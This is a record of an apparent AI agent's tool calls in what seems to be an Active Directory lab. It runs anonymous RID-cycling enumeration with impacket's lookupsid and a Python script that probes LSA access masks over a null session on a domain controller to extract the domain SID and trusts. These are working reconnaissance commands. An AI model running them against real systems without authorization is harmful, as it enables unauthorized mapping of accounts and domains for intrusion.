# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"RID 循环枚举账号并测试 LSA 访问掩码","directly_call_tool_params_group":[{"identifier":"rid_cycle_dc02","params":{"accepted-exit-codes":"0","command":"cd /tmp \u0026\u0026 timeout 120 python3 ~/.local/bin/lookupsid.py -no-pass @192.168.56.11 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn' | head -80","timeout":180},"reason":"用 lookupsid 对 DC02 做匿名 RID 循环枚举账号","tool_name":"bash"},{"identifier":"lsa_masks_dc02","params":{"accepted-exit-codes":"0","command":"cat \u003e /tmp/goad/lsa3.py \u003c\u003c'PY'\nfrom impacket.dcerpc.v5 import transport, lsad\nip='192.168.56.11'\nt=transport.SMBTransport(ip,445,r'\\lsarpc','','','')\nd=t.get_dce_rpc(); d.connect(); d.bind(lsad.MSRPC_UUID_LSAD)\nprint('bind lsarpc OK')\nfor mask,label in [(0x00000001,'VIEW_LOCAL_INFORMATION'),(0x00000002,'VIEW_AUDIT_INFORMATION'),(0x00000004,'GET_PRIVATE_INFORMATION'),(0x00000008,'TRUST_ADMIN'),(0x00000010,'CREATE_ACCOUNT'),(0x00000020,'CREATE_SECRET'),(0x00000080,'LOOKUP_NAMES'),(0x00080000,'VIEW_LOCAL_INFORMATION_2')]:\n    try:\n        r=lsad.hLsarOpenPolicy2(d, mask)\n        print(' mask 0x%08x %-26s OK' % (mask,label))\n        ph=r['PolicyHandle']\n        try:\n            info=lsad.hLsarQueryInformationPolicy2(d, ph, lsad.POLICY_INFORMATION_CLASS.PolicyPrimaryDomainInformation)\n            pd=info['PolicyInformation']['PrimaryDomainInfoBasic']\n            print('   domain=%s sid=%s' % (pd['DomainNameBuffer'], pd['DomainSid'].formatCanonical()))\n        except Exception as e:\n            print('   domain info ERR:', str(e)[:120])\n        try:\n            td=lsad.hLsarEnumerateTrustedDomains(d, ph)\n            print('   trusts:', [x['Name'] for x in td['EnumerationBuffer']['Domains']])\n        except Exception as e:\n            print('   trusts ERR:', str(e)[:120])\n        break\n    except Exception as e:\n        print(' mask 0x%08x %-26s DENIED %s' % (mask,label,str(e)[:90]))\nPY\npython3 /tmp/goad/lsa3.py 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn'","timeout":180},"reason":"在 DC02 上逐个访问掩码测试 LSA 策略打开与信任枚举","tool_name":"bash"}],"identifier":"rid_and_lsa_dc02"}
```

